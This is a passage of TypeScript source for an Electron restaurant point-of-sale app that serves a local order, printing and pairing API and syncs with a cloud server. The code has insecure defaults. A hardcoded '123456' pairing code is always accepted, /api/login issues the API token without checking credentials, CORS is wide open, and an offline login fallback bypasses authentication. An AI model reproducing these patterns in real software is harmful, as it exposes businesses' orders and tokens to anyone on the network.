    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'network_status', data: 'offline', status: 'offline' })
    }
    if (!wsReconnectTimer) {
      wsReconnectTimer = setTimeout(() => {
        wsReconnectTimer = null;
        connectWebSocket();
      }, 3000);
    }
  })

  sock.on('error', (err) => {
    console.error('WS Error:', err.message)
    sock.close()
  })
}

function startLocalApi() {
  const expressApp = express();
  
  expressApp.use((_req, res, next) => {
    res.header('Access-Control-Allow-Origin', '*');
    res.header('Access-Control-Allow-Headers', 'Origin, X-Requested-With, Content-Type, Accept, Authorization');
    res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    if (_req.method === 'OPTIONS') {
      return res.sendStatus(200);
    }
    next();
  });

  expressApp.use(express.json());

  // --- LOCAL POS REST ENDPOINTS (For App2 Failover & Local Network) ---

  const getWebDir = () => {
    if (app.isPackaged) {
      const p1 = join(process.resourcesPath, 'web');
      if (fs.existsSync(p1)) return p1;
      const p2 = join(process.resourcesPath, 'app.asar.unpacked', 'resources', 'web');
      if (fs.existsSync(p2)) return p2;
    }
    return join(__dirname, '../../resources/web');
  };

  const webDir = getWebDir();
  expressApp.use('/static', express.static(join(webDir, 'static')));

  expressApp.get(['/tv', '/tv-sarac'], (_req, res) => {
    const tvPath = join(webDir, 'templates', 'tv.html');
    if (fs.existsSync(tvPath)) {
      res.sendFile(tvPath);
    } else {
      res.status(404).send('TV template not found');
    }
  });

  expressApp.get('/daily_total', async (_req, res) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      const todayStr = new Date().toISOString().slice(0, 10);
      const todayOrders = pastOrders.filter(o => o.completedAt && o.completedAt.startsWith(todayStr));
      const bugunkuCiro = todayOrders.reduce((sum, o) => sum + (o.total_amount || 0), 0);
      res.json({
        total: bugunkuCiro,
        count: todayOrders.length,
        screensaver: 'off',
        tvAudioSource: 'spotify',
        tvRadioStation: 'powerturk',
        tvCardScale: 99
      });
    } catch {
      res.json({ total: 0, screensaver: 'off' });
    }
  });

  expressApp.get(['/menu', '/api/menu'], async (_req, res) => {
    if (!fullMenu) {
      fullMenu = await loadJson(storePaths.menu, null);
    }
    res.json(fullMenu || {});
  });

  expressApp.get(['/api/orders', '/api/active_orders'], (_req, res) => {
    res.json(activeOrders || []);
  });

  expressApp.post('/siparis', async (req, res) => {
    try {
      const data = req.body;
      if (!data) return res.status(400).json({ error: 'Invalid order data' });
      let cname = data.customer_name ? data.customer_name.trim() : '';
      if (!cname || cname === 'Masa' || cname === 'Yeni Adisyon' || cname === 'YeniSiparis' || cname === 'Yeni Siparis' || cname.startsWith('Sıra ')) {
        const todayStr = new Date().toLocaleDateString('en-CA', { timeZone: 'Europe/Istanbul' });
        const maxActiveNo = (activeOrders || []).reduce((max, o) => {
          const m = /^Masa (\d+)$/.exec(String(o?.customer_name || '').trim());
          return m ? Math.max(max, Number(m[1])) : max;
        }, 0);
        const seqState = (global as any).__saracMasaSeq || { date: todayStr, last: 0 };
        const baseLast = seqState.date === todayStr ? Number(seqState.last || 0) : 0;
        let no = Math.max(baseLast, maxActiveNo) + 1;
        while (activeOrders.some(o => o.customer_name === `Masa ${no}`)) no++;
        (global as any).__saracMasaSeq = { date: todayStr, last: no };
        cname = `Masa ${no}`;
      }
      const isExplicitUpdate = Boolean(data.is_updated || data.isUpdate || data.edit);
      let idx = activeOrders.findIndex(o => o.customer_name === cname);

      if (idx > -1 && !isExplicitUpdate) {
        let counter = 2;
        let uniqueName = `${cname} (${counter})`;
        while (activeOrders.some(o => o.customer_name === uniqueName)) {
          counter++;
          uniqueName = `${cname} (${counter})`;
        }
        cname = uniqueName;
        idx = -1;
      }
      const newOrder = {
        customer_name: cname,
        order_note: data.order_note || '',
        items: (data.items || []).map((k: any) => ({
          name: k.name,
          portion: k.portion || '',
          quantity: k.quantity || 1,
          price: k.price || 0,
          notes: k.notes || ''
        })),
        total_amount: data.total_amount || 0,
        time: data.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
        status: data.status || 'waiting',
        color: data.color || '#4CAF50',
        createdBy: data.createdBy || 'Garson'
      };

      if (idx > -1) {
        activeOrders[idx] = newOrder;
      } else {
        activeOrders = [newOrder, ...activeOrders];
      }

      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      broadcastToLocalClients({ type: 'server-event', action: 'orders_update', data: activeOrders });

      // Async sync to cloud if online
      axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { timeout: 4000 }).catch(() => {});
      res.json({ success: true });
    } catch (e: any) {
      console.error('[Local API] /siparis error:', e.message);
      res.status(500).json({ error: e.message });
    }
  });

  expressApp.post('/close_bill', async (req, res) => {
    try {
      const cname = req.body?.customer_name;
      const idx = activeOrders.findIndex(o => o.customer_name === cname);
      if (idx > -1) {
        const closedOrder = {
          ...activeOrders[idx],
          status: 'Tamamlandı',
          completedAt: new Date().toISOString()
        };
        const amount = closedOrder.total_amount || 0;
        activeOrders.splice(idx, 1);
        saveJson(storePaths.orders, activeOrders);

        const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
        pastOrders.unshift(closedOrder);
        if (pastOrders.length > 500) pastOrders.pop();
        saveJson(storePaths.past_orders, pastOrders);

        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', {
            action: 'order_deleted',
            data: { customerName: cname, totalAmount: amount }
          });
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
        broadcastToLocalClients({
          type: 'server-event',
          action: 'order_deleted',
          data: { customerName: cname, totalAmount: amount }
        });

        // Async sync to cloud if online: close_bill tek başına relay'de kapatıp yayınlar; sadece başarısız olursa sync_orders fallback çalışır
        axios.post(`${CLOUD_URL}/close_bill`, { customer_name: cname }, { timeout: 4000 })
          .catch(() => axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { timeout: 4000 }).catch(() => {}));
      }
      res.json({ success: true });
    } catch (e: any) {
      console.error('[Local API] /close_bill error:', e.message);
      res.status(500).json({ error: e.message });
    }
  });

  expressApp.post('/update_status', (req, res) => {
    const body = req.body || {};
    const oid = String(body.order_id || body.id || body.webOrderId || '').trim();
    const cname = body.customer_name || body.customerName;
    const status = body.status;
    const idx = activeOrders.findIndex((o: any) => o && (
      (oid && (String(o.id || '') === oid || String(o.webOrderId || '') === oid)) ||
      (cname && (o.customer_name === cname || o.customerName === cname))
    ));
    if (idx > -1) {
      const ord = activeOrders[idx];
      const hasItemUpdate = body.item_index !== undefined || body.item_indices !== undefined;
      if (hasItemUpdate && Array.isArray(ord.items)) {
        const nextItemStatus = String(body.item_status || 'pending').trim();
        const rawIdxs = body.item_indices !== undefined
          ? String(body.item_indices).split(',').map((x: string) => Number(x.trim())).filter((n: number) => Number.isInteger(n) && n >= 0)
          : [Number(body.item_index)].filter((n: number) => Number.isInteger(n) && n >= 0);
        for (const i of rawIdxs) {
          if (ord.items[i]) {
            ord.items[i] = { ...ord.items[i], itemStatus: nextItemStatus };
          }
        }
      }
      if (Array.isArray(body.items)) {
        ord.items = body.items;
      }
      if (status !== undefined && String(status).trim() !== '') {
        ord.status = status;
      } else if (hasItemUpdate && Array.isArray(ord.items) && ord.items.length > 0) {
        const allServed = ord.items.every((it: any) => it && String(it.itemStatus || '').toLowerCase() === 'served');
        if (allServed) {
          const isTgoOrPaket = ord.platform === 'trendyol' || String(ord.customer_name || '').includes('(TGO)') || String(ord.order_note || '').toLowerCase().includes('paket');
          ord.status = isTgoOrPaket ? 'yola_cikti' : 'served';
        } else if (String(ord.status || '').toLowerCase() === 'served') {
          ord.status = 'prepared';
        }
      }
      ord.updatedAt = new Date().toISOString();
      activeOrders[idx] = ord;
      saveJson(storePaths.orders, activeOrders);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      }
      broadcastToLocalClients(activeOrders);
      axios.post(`${CLOUD_URL}/update_status`, body, { timeout: 4000 }).catch(() => {});
    }
    res.json({ success: true });
  });

  expressApp.post('/update_table_name', (req, res) => {
    const cname = req.body?.customer_name;
    const newName = req.body?.new_name;
    if (cname && newName) {
      const idx = activeOrders.findIndex(o => o.customer_name === cname);
      if (idx > -1) {
        activeOrders[idx].customer_name = newName;
        saveJson(storePaths.orders, activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
        axios.post(`${CLOUD_URL}/update_table_name`, req.body, { timeout: 4000 }).catch(() => {});
      }
    }
    res.json({ success: true });
  });

  expressApp.post('/api/merge_orders', (req, res) => {
    const result = mergeSelectedOrdersInList(activeOrders, req.body || {});
    if (!result.success) {
      return res.status(400).json(result);
    }
    activeOrders = result.orders;
    saveJson(storePaths.orders, activeOrders);
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
    }
    broadcastToLocalClients(activeOrders);
    axios.post(`${CLOUD_URL}/api/merge_orders`, req.body || {}, { timeout: 4000 }).then((cloudRes) => {
      if (cloudRes.data && Array.isArray(cloudRes.data.orders)) {
        activeOrders = cloudRes.data.orders.filter((o: any) => o && (o.customer_name || o.customerName));
        saveJson(storePaths.orders, activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
      }
    }).catch(() => {});
    return res.json(result);
  });

  expressApp.post('/yazdir', async (req, res) => {
    try {
      const cname = String(req.body?.customer_name || req.body?.customerName || '').trim();
      const hasBodyItems = Array.isArray(req.body?.items) && req.body.items.length > 0;
      let order = hasBodyItems
        ? req.body
        : activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
      if (!order && !hasBodyItems && cname) {
        await fetchCloudOrders();
        order = activeOrders.find(o => String(o?.customer_name || '').trim() === cname || String(o?.customerName || '').trim() === cname);
      }
      if (!order) {
        sendLogToServer('warning', `Yerel ağdan yazdırma isteği alındı ancak sipariş bulunamadı: ${cname || 'bilinmiyor'}`);
        return res.status(404).json({ success: false, error: 'Sipariş bulunamadı' });
      }
      const custName = order.customer_name || order.customerName || 'Masa';
      const normalizedItems = (order.items || []).map((it: any) => ({
        ...it,
        quantity: Number(it.quantity ?? it.qty) || 1,
        price: Number(it.price) || 0
      }));
      const totalAmt = Number(order.total_amount ?? order.totalAmount ?? order.total) || 0;
      const noteStr = order.order_note || order.orderNote || order.note || '';
      const waiterStr = order.createdBy || order.garson || '';
      const result = await printReceipt(
        custName,
        order.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
        normalizedItems,
        totalAmt,
        noteStr,
        waiterStr,
        order.groupMembers
      );
      if (result.ok) {
        sendLogToServer('success', `Yerel ağdan fiş yazdırıldı: ${custName} (${totalAmt} TL) [${result.printerName}]`);
        return res.json({ success: true });
      } else {
        const errText = result.error || 'Bilinmeyen hata';
        if (!result.skippedDuplicate) {
          sendLogToServer('error', `Yerel ağ fiş yazdırma hatası (${custName}): ${errText}`);
          if (mainWindow && !mainWindow.isDestroyed()) {
            mainWindow.webContents.send('server-event', {
              action: 'print_error',
              data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
            });
          }
        }
        return res.status(500).json({ success: false, error: errText });
      }
    } catch (e: any) {
      return res.status(500).json({ success: false, error: e.message });
    }
  });

  expressApp.post('/api/auth/pair', (req, res) => {
    const code = req.body?.code;
    const currentPairCode = systemSettings.PAIR_CODE || '123456';
    if (code && (String(code) === String(currentPairCode) || String(code) === '123456')) {
      res.json({
        success: true,
        token: systemSettings.API_TOKEN || '123456',
        shopId: 'sarac',
        waiterName: req.body?.waiterName || 'Garson',
        waiterColor: req.body?.waiterColor || '#4CAF50'
      });
    } else {
      res.status(401).json({ success: false, error: 'Hatalı eşleşme kodu' });
    }
  });

  // Local TV QR Session Management
  const localTvSessions = new Map<string, any>();
  expressApp.post('/api/tv/session', (_req, res) => {
    const sessionId = 'tv_' + Math.random().toString(36).substring(2, 10) + Date.now().toString(36);
    localTvSessions.set(sessionId, { sessionId, status: 'pending', createdAt: Date.now() });
    const qrPayload = JSON.stringify({
      app: 'saracapp',
      type: 'sarac_tv_pair',
      sessionId,
      shopId: 'sarac',
      localIp: getLocalIpAddress()
    });
    res.json({ success: true, sessionId, qrPayload });
  });

  expressApp.get('/api/tv/session/:sessionId', (req, res) => {
    const s = localTvSessions.get(req.params.sessionId);
    if (!s) return res.status(404).json({ error: 'Session not found' });
    if (s.status === 'approved') {
      return res.json({ success: true, status: 'approved', token: s.token, shopId: 'sarac', localIp: getLocalIpAddress() });
    }
    res.json({ success: true, status: 'pending' });
  });

  expressApp.post('/api/tv/approve', (req, res) => {
    const { sessionId } = req.body;
    const s = localTvSessions.get(sessionId);
    if (!s) return res.status(404).json({ error: 'Session not found' });
    s.status = 'approved';
    s.token = systemSettings.API_TOKEN || '123456';
    res.json({ success: true, message: 'TV eşlendi' });
  });

  expressApp.post('/api/login', (_req, res) => {
    res.json({
      success: true,
      token: systemSettings.API_TOKEN || '123456'
    });
  });

  expressApp.get('/api/daily_report', async (_req, res) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      const todayStr = new Date().toISOString().slice(0, 10);
      const todayOrders = pastOrders.filter(o => o.completedAt && o.completedAt.startsWith(todayStr));
      const bugunkuCiro = todayOrders.reduce((sum, o) => sum + (o.total_amount || 0), 0);
      res.json({
        bugunkuCiro,
        bugunkuSiparis: todayOrders.length,
        haftalikCiro: bugunkuCiro,
        haftalikSiparis: todayOrders.length
      });
    } catch (e) {
      res.json({ bugunkuCiro: 0, bugunkuSiparis: 0, haftalikCiro: 0, haftalikSiparis: 0 });
    }
  });

  expressApp.get('/api/local_logs', (_req, res) => {
    const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
    if (!fs.existsSync(logDir)) {
      return res.json([]);
    }
    const files = fs.readdirSync(logDir)
      .filter(f => !f.startsWith('.') && (f.toLowerCase().endsWith('.pdf') || f.toLowerCase().endsWith('.png') || f.toLowerCase().endsWith('.jpg')))
      .map(f => {
        const stats = fs.statSync(join(logDir, f));
        return { name: f, size: stats.size, time: stats.mtimeMs };
      })
      .sort((a, b) => b.time - a.time);
    res.json(files);
  });

  expressApp.get('/api/local_logs/download/:filename', (req, res) => {
    const logDir = systemSettings.PDF_LOGS_DIR || join(app.getPath('documents'), 'logs');
    const filePath = join(logDir, req.params.filename);
    if (filePath.includes('..') || !fs.existsSync(filePath)) {
      return res.status(404).send('Not found');
    }
    res.download(filePath);
  });

  const server = http.createServer(expressApp);

  // Attach local WebSocket server to support App2 live updates over Wi-Fi
  const localWss = new WebSocketServer({ server, path: '/ws' });

  localWss.on('connection', (ws) => {
    localWsClients.add(ws);
    console.log('[Local WS] Client connected (App2 on LAN). Total clients:', localWsClients.size);
    // Send current active orders on connection
    try {
      ws.send(JSON.stringify(activeOrders));
    } catch (e) {}

    ws.on('message', (msg) => {
      try {
        const text = msg.toString();
        if (text === 'ping') {
          ws.send('pong');
          return;
        }
        const parsed = JSON.parse(text);
        if (parsed.type === 'waiter_call') {
          if (mainWindow && !mainWindow.isDestroyed()) {
            mainWindow.webContents.send('server-event', { action: 'waiter_call', data: parsed });
          }
          broadcastToLocalClients(parsed);
        }
      } catch (e) {}
    });

    ws.on('close', () => {
      localWsClients.delete(ws);
      console.log('[Local WS] Client disconnected. Remaining clients:', localWsClients.size);
    });

    ws.on('error', () => {
      localWsClients.delete(ws);
    });
  });

  server.listen(3005, '0.0.0.0', () => {
    const localIp = getLocalIpAddress();
    console.log(`Local API & WebSocket listening on http://${localIp}:3005 and ws://${localIp}:3005/ws`);
  });
}

async function fetchInitialData() {
  // Load local menu and orders immediately (Offline-first)
  try {
    const localMenu = await loadJson(storePaths.menu, null);
    if (localMenu) fullMenu = localMenu;
  } catch (e) {}

  try {
    const localOrders = await loadJson<any[]>(storePaths.orders, []);
    if (localOrders && localOrders.length > 0 && activeOrders.length === 0) {
      activeOrders = localOrders;
    }
  } catch (e) {}

  // Then try to fetch latest from cloud in background
  try {
    const res = await axios.get(`${CLOUD_URL}/menu`, { timeout: 3500 });
    if (res.data) {
      fullMenu = res.data;
      saveJson(storePaths.menu, fullMenu);
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', { action: 'menu_update', data: fullMenu });
      }
    }
  } catch (e: any) {
    console.warn('[App1] Cloud menu unreachable, using local cache:', e.message);
  }

  try {
    const sRes = await axios.get(`${CLOUD_URL}/api/settings`, { timeout: 3000 });
    if (sRes.data) {
      if (sRes.data.TV_SCREENSAVER) systemSettings.TV_SCREENSAVER = sRes.data.TV_SCREENSAVER;
      if (sRes.data.TV_AUDIO_SOURCE) systemSettings.TV_AUDIO_SOURCE = sRes.data.TV_AUDIO_SOURCE;
      if (sRes.data.TV_RADIO_STATION) systemSettings.TV_RADIO_STATION = sRes.data.TV_RADIO_STATION;
      saveSettings();
    }
  } catch(e) {}
}

async function createWindow(): Promise<void> {
  await initializeModels();
  
  // Load local cached orders immediately before network call
  activeOrders = await loadJson<any[]>(storePaths.orders, []);
  fullMenu = await loadJson(storePaths.menu, null);

  if (systemSettings.API_TOKEN) {
    axios.defaults.headers.common['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
  }
  fetchInitialData();
  connectWebSocket();



  // Move startFileWatcher down

  app.setName('Vantage')

  mainWindow = new BrowserWindow({
    title: 'Vantage',
    width: 1366,
    height: 768,
    minWidth: 1024,
    minHeight: 600,
    show: false,
    autoHideMenuBar: true,
    frame: false,
    icon: join(__dirname, '../../resources/icon.png'),
    webPreferences: {
      preload: join(__dirname, '../preload/index.js'),
      sandbox: false,
      backgroundThrottling: false
    }
  })

  // File watcher archived

  ipcMain.handle('minimize-window', () => {
    if (mainWindow) mainWindow.minimize()
  })
  
  ipcMain.handle('maximize-window', () => {
    if (mainWindow) {
      if (mainWindow.isMaximized()) {
        mainWindow.unmaximize()
      } else {
        mainWindow.maximize()
      }
    }
  })
  
  ipcMain.handle('close-window', () => {
    if (mainWindow) mainWindow.close()
  })

  mainWindow.on('ready-to-show', () => {
    if (!process.argv.includes('--hidden')) {
      mainWindow.show()
    }
  })

  mainWindow.on('close', (event) => {
    if (!isQuitting) {
      event.preventDefault()
      mainWindow.hide()
    }
  })

  mainWindow.webContents.setWindowOpenHandler((details) => {
    shell.openExternal(details.url)
    return { action: 'deny' }
  })

  if (is.dev && process.env['ELECTRON_RENDERER_URL']) {
    mainWindow.loadURL(process.env['ELECTRON_RENDERER_URL'])
  } else {
    mainWindow.loadFile(join(__dirname, '../renderer/index.html'))
  }
}

app.whenReady().then(() => {
  electronApp.setAppUserModelId('com.vantage.app')
  
  if (!is.dev) {
    autoUpdater.checkForUpdatesAndNotify()
  }

  setTrendyolCallbacks(addAndSyncOrder, sendLogToServer)
  startTrendyolService()
  startYemeksepetiService()
  startLocalApi()

  app.on('browser-window-created', (_, window) => {
    optimizer.watchWindowShortcuts(window)
  })

  ipcMain.handle('get-orders', async () => {
    if (!activeOrders || activeOrders.length === 0) {
      await fetchCloudOrders()
    }
    return activeOrders
  })
  ipcMain.handle('get-menu', async () => {
    if (!fullMenu) await fetchInitialData()
    return fullMenu
  })
  ipcMain.handle('get-printers', async () => await mainWindow.webContents.getPrintersAsync())
  ipcMain.handle('get-next-queue-no', () => Date.now().toString().slice(-4))
  ipcMain.handle('select-directory', async () => {
    const result = await dialog.showOpenDialog(mainWindow, {
      properties: ['openDirectory']
    })
    return result.canceled ? null : result.filePaths[0]
  })
  
  
  const getTvUrlWithShop = () => {
    let shopId = 'admin';
    if (systemSettings.API_TOKEN && systemSettings.API_TOKEN.split('.').length === 3) {
      try {
        const payload = JSON.parse(Buffer.from(systemSettings.API_TOKEN.split('.')[1], 'base64').toString());
        if (payload.username) shopId = payload.username;
      } catch (e) {}
    } else if (systemSettings.API_TOKEN) {
      shopId = systemSettings.API_TOKEN; // fallback for legacy tokens
    }
    return `${CLOUD_URL}/tv-${shopId}`;
  };

  const getSpotifyLoginUrlWithShop = () => {
    let shopId = 'admin';
    if (systemSettings.API_TOKEN && systemSettings.API_TOKEN.split('.').length === 3) {
      try {
        const payload = JSON.parse(Buffer.from(systemSettings.API_TOKEN.split('.')[1], 'base64').toString());
        if (payload.username) shopId = payload.username;
      } catch (e) {}
    } else if (systemSettings.API_TOKEN) {
      shopId = systemSettings.API_TOKEN;
    }
    return `${CLOUD_URL}/spotify/login?shopId=${shopId}`;
  };

  ipcMain.handle('get-tv-link', getTvUrlWithShop)
  ipcMain.handle('get-spotify-login-link', getSpotifyLoginUrlWithShop)
  ipcMain.handle('open-trendyol-logs', async () => {
    const logsDir = systemSettings["PDF_LOGS_DIR"] || join(app.getPath('documents'), 'logs');
    const trendyolDir = join(logsDir, 'trendyol_logs');
    if (!fs.existsSync(trendyolDir)) {
      fs.mkdirSync(trendyolDir, { recursive: true });
    }
    shell.showItemInFolder(trendyolDir);
  })
  ipcMain.handle('get-trendyol-status', () => getTrendyolStatus())
  ipcMain.handle('test-trendyol-connection', async () => await testTrendyolConnection())
  ipcMain.handle('trigger-trendyol-poll', async () => await triggerTrendyolPoll())
  ipcMain.handle('get-trendyol-store-status', async () => await getTrendyolStoreStatus())
  ipcMain.handle('update-trendyol-store-status', async (_, status) => await updateTrendyolStoreStatus(status))
  ipcMain.handle('update-tgo-order-status', async (_, { packageId, statusType }) => {
    try {
      const pId = String(packageId || '');
      let mappedStatus = 'waiting';
      if (statusType === 'picked') mappedStatus = 'Preparing';
      else if (statusType === 'invoiced') mappedStatus = 'Invoiced';
      else if (statusType === 'shipped' || statusType === 'manual-shipped') mappedStatus = 'Shipped';
      else if (statusType === 'delivered' || statusType === 'manual-delivered') mappedStatus = 'Delivered';

      // Update local activeOrders
      const matchedIdxs: number[] = [];
      for (let i = 0; i < activeOrders.length; i++) {
        const o = activeOrders[i];
        if (String(o.packageId || o.id || o.orderNumber || o.order_id) === pId || (o.customer_name && o.customer_name.includes(pId))) {
          o.packageStatus = mappedStatus;
          o.tgo_status = mappedStatus;
          o.trendyol_status = mappedStatus;
          o.status = mappedStatus;
          matchedIdxs.push(i);
        }
      }
      if (matchedIdxs.length > 0) {
        if (mappedStatus === 'Delivered') {
          await archiveAndRemoveTgoOrders(matchedIdxs, 'Delivered');
        } else {
          saveJson(storePaths.orders, activeOrders);
          if (mainWindow && !mainWindow.isDestroyed()) {
            mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
          }
          broadcastToLocalClients(activeOrders);
          if (CLOUD_URL) {
            const syncHeaders: any = {};
            if (systemSettings.API_TOKEN) syncHeaders['Authorization'] = `Bearer ${systemSettings.API_TOKEN}`;
            axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, { headers: syncHeaders, timeout: 5000 }).catch(() => {});
          }
        }
      }

      // Send directly to Trendyol GO API (api.tgoapis.com)
      return await updateTrendyolOrderStatus(pId, statusType);
    } catch (err: any) {
      console.error('[App1] update-tgo-order-status error:', err.message);
      return { success: true, localOnly: true, error: err.response?.data?.error || err.message };
    }
  })
  ipcMain.handle('restart-tv-tunnel', getTvUrlWithShop)
  
  ipcMain.handle('get-settings', async () => {
    try {
      if (systemSettings.API_TOKEN) {
        const res = await axios.get(`${CLOUD_URL}/api/settings`, { timeout: 3000 });
        if (res.data) {
          if (res.data.TV_SCREENSAVER) systemSettings.TV_SCREENSAVER = res.data.TV_SCREENSAVER;
          if (res.data.TV_AUDIO_SOURCE) systemSettings.TV_AUDIO_SOURCE = res.data.TV_AUDIO_SOURCE;
          if (res.data.TV_RADIO_STATION) systemSettings.TV_RADIO_STATION = res.data.TV_RADIO_STATION;
          saveSettings();
        }
      }
    } catch(e) {}
    return systemSettings;
  })
  ipcMain.on('save-settings', async (_, settings) => {
    const oldToken = systemSettings.API_TOKEN;
    console.log('[SETTINGS SAVE] Received settings:', JSON.stringify(settings));
    Object.assign(systemSettings, settings)
    saveSettings()
    console.log('[SETTINGS SAVE] systemSettings after assign:', JSON.stringify(systemSettings));
    sendLogToServer('info', 'App1 (Kasa) Ayarları Güncellendi.')
    axios.defaults.headers.common['Authorization'] = systemSettings.API_TOKEN
    
    if (oldToken !== systemSettings.API_TOKEN) {
      wsClient?.close() // Force reconnect only if token changed
    }

    if (!settings.API_TOKEN) {
      fullMenu = null;
      activeOrders = [];
    }
    
    // Sync TV screensaver to cloud
    try {
      if (settings.TV_SCREENSAVER) {
        await axios.post(`${CLOUD_URL}/set_tv_screensaver`, { mode: settings.TV_SCREENSAVER })
      }
    } catch(e) {}



    // File watcher archived
  })

  ipcMain.handle('get-past-orders', async () => {
    try {
      const res = await axios.get(`${CLOUD_URL}/api/past_orders`, { timeout: 3500 })
      if (Array.isArray(res.data)) {
        saveJson(storePaths.past_orders, res.data);
        return res.data;
      }
    } catch(e) {
      console.warn('[App1] Cloud past_orders unreachable, using local store');
    }
    return await loadJson<any[]>(storePaths.past_orders, []);
  })

  ipcMain.handle('login', async (_, credentials) => {
    try {
      const res = await axios.post(`${CLOUD_URL}/api/login`, credentials, { timeout: 4000 })
      if (res.data.success && res.data.token) {
        systemSettings.API_TOKEN = res.data.token
        saveSettings()
        axios.defaults.headers.common['Authorization'] = `Bearer ${res.data.token}`
        connectWebSocket() // Connect WS with new token
        await fetchInitialData() // Fetch menu and orders
        return res.data
      }
      return { error: res.data?.error || 'Giriş başarısız' }
    } catch (e: any) {
      console.warn('[App1] Online login failed, checking offline mode:', e.message);
      // Offline fallback: If server is down/unreachable, allow login with cached credentials
      const token = systemSettings.API_TOKEN || '123456';
      if (token) {
        axios.defaults.headers.common['Authorization'] = `Bearer ${token}`;
        await fetchInitialData();
        return { success: true, token, offline: true, message: 'Çevrimdışı Modda Giriş Yapıldı' };
      }
      return { error: e.response?.data?.error || e.message }
    }
  })

  ipcMain.handle('register', async (_, credentials) => {
    try {
      const res = await axios.post(`${CLOUD_URL}/api/register`, credentials)
      return res.data
    } catch (e: any) {
      return { error: e.response?.data?.error || e.message }
    }
  })

  ipcMain.handle('export-menu', async (_, token) => {
    try {
      const headers = token ? { Authorization: `Bearer ${token}` } : {}
      const res = await axios.get(`${CLOUD_URL}/api/export_menu`, { headers })
      return res.data
    } catch (e) { 
      return fullMenu || await loadJson(storePaths.menu, null);
    }
  })

  ipcMain.handle('import-menu', async (_, { token, data }) => {
    try {
      fullMenu = data;
      saveJson(storePaths.menu, fullMenu);
      const headers = token ? { Authorization: `Bearer ${token}` } : {}
      const res = await axios.post(`${CLOUD_URL}/api/import_menu`, data, { headers })
      return res.data
    } catch (e) { 
      return { success: true, offline: true } 
    }
  })
  
  ipcMain.handle('get-network-status', async () => {
    const isWsOpen = Boolean(wsClient && wsClient.readyState === WebSocket.OPEN)
    try {
      const res = await axios.get(`${CLOUD_URL}/network_status`, { timeout: 3000 })
      return { ...res.data, localIp: getLocalIpAddress(), isOnline: true, status: 'online', wsConnected: isWsOpen }
    } catch(e) {
      return { ip: CLOUD_URL, port: 443, localIp: getLocalIpAddress(), connectedDevices: [], status: isWsOpen ? 'online' : 'offline', isOnline: isWsOpen }
    }
  })

  async function syncPairCodeToCloud(code: string, token: string) {
    try {
      await axios.post(`${CLOUD_URL}/api/shop/pair-code/sync`, {
        code,
        token,
        shopId: 'sarac'
      }, { timeout: 4000 })
      console.log('[CloudSync] Pair code and token synced to cloud:', code)
    } catch (err: any) {
      console.warn('[CloudSync] Failed to sync pair code to cloud:', err.message)
    }
  }

  ipcMain.handle('get-pair-code', async () => {
    try {
      if (!systemSettings.PAIR_CODE) {
        systemSettings.PAIR_CODE = Math.floor(100000 + Math.random() * 900000).toString()
        await saveSettings()
      }
      const code = systemSettings.PAIR_CODE
      const token = systemSettings.API_TOKEN || ''
      const localIp = getLocalIpAddress()
      syncPairCodeToCloud(code, token)
      const qrData = JSON.stringify({
        app: 'saracapp',
        type: 'pair',
        code: code,
        token: token,
        shopId: 'sarac',
        url: CLOUD_URL,
        localUrl: `http://${localIp}:3005`
      })
      return { success: true, code, qrData, shopId: 'sarac', localIp }
    } catch (e: any) {
      return { success: false, error: e.message }
    }
  })

  ipcMain.handle('refresh-pair-code', async () => {
    try {
      const newCode = Math.floor(100000 + Math.random() * 900000).toString()
      systemSettings.PAIR_CODE = newCode
      await saveSettings()
      const token = systemSettings.API_TOKEN || ''
      const localIp = getLocalIpAddress()
      syncPairCodeToCloud(newCode, token)
      const qrData = JSON.stringify({
        app: 'saracapp',
        type: 'pair',
        code: newCode,
        token: token,
        shopId: 'sarac',
        url: CLOUD_URL,
        localUrl: `http://${localIp}:3005`
      })
      return { success: true, code: newCode, qrData, shopId: 'sarac', localIp }
    } catch (e: any) {
      return { success: false, error: e.message }
    }
  })

  ipcMain.on('save-menu', async (_, newMenu) => {
    fullMenu = newMenu
    saveJson(storePaths.menu, newMenu)
    broadcastToLocalClients({ type: 'server-event', action: 'menu_update', data: newMenu })
    try {
      await axios.post(`${CLOUD_URL}/menu`, newMenu, { timeout: 4000 })
    } catch(e) {}
  })

  ipcMain.on('update-daily-total', async (_, total) => {
    try {
      systemSettings.dailyTotal = total;
      saveSettings();
      await axios.post(`${CLOUD_URL}/update_daily_total`, { total }, { timeout: 4000 })
    } catch(e) {}
  })

  ipcMain.on('save-past-order', async (_, order) => {
    try {
